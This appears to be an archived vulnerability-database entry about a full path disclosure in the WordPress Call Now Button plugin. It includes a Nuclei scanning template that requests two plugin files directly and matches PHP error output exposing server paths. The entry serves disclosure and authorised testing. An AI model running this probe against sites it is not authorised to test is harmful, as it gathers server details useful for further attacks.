---
title: 'wp-call-now-button-fpd: WordPress Call Now Button - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Call Now Button
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-call-now-button-fpd.yaml
biupoc_url: https://poc.biu.life/ti/axdz9r7j0SQGKWrX5KJQxILV7y-Ctg3ARcFCsLtR_GakLFPSInXsDZdSomedIGdNlvhvSN-rMpDKlPC79bXwNyQaA_2W_VT8LQOi5eB9Q_vdB7OlteIsX61X
references:
- https://cve.imfht.com/poc_detail/8e8a48c36a3f3999f2eb92c3b89c4865945d2b51?lang=en
- https://cve.imfht.com/poc_detail/8e8a48c36a3f3999f2eb92c3b89c4865945d2b51
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-call-now-button-fpd.yaml
- https://wordpress.org/plugins/call-now-button/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/call-now-button
---

# wp-call-now-button-fpd: WordPress Call Now Button - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/axdz9r7j0SQGKWrX5KJQxILV7y-Ctg3ARcFCsLtR_GakLFPSInXsDZdSomedIGdNlvhvSN-rMpDKlPC79bXwNyQaA_2W_VT8LQOi5eB9Q_vdB7OlteIsX61X) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Call Now Button
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Plugin Call Now Button files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-call-now-button-fpd

info:
  name: WordPress Call Now Button - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Call Now Button files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/call-now-button/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/call-now-button"
  tags: wp,wordpress,wp-plugin,fpd,call-now-button,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/call-now-button/call-now-button.php"
      - "{{BaseURL}}/wp-content/plugins/call-now-button/src/renderers/noop/class-nooprenderer.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "call-now-button")'
        condition: and
# digest: 4a0a0047304502202ca7de7a7091f551b9fe54986eb2aeb91c374f12947a4370eb52d54fa6cf4d23022100cf839ed503af1014253152535f17173a0d84383a2ea46ff76cc945f73cb1b6cc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-call-now-button-fpd-wordpress-call-now-button-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-call-now-button-fpd-wordpress-call-now-button-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-call-now-button-fpd.yaml
- https://cve.imfht.com/poc_detail/8e8a48c36a3f3999f2eb92c3b89c4865945d2b51?lang=en
- https://cve.imfht.com/poc_detail/8e8a48c36a3f3999f2eb92c3b89c4865945d2b51
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-call-now-button-fpd.yaml
- https://wordpress.org/plugins/call-now-button/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/call-now-button
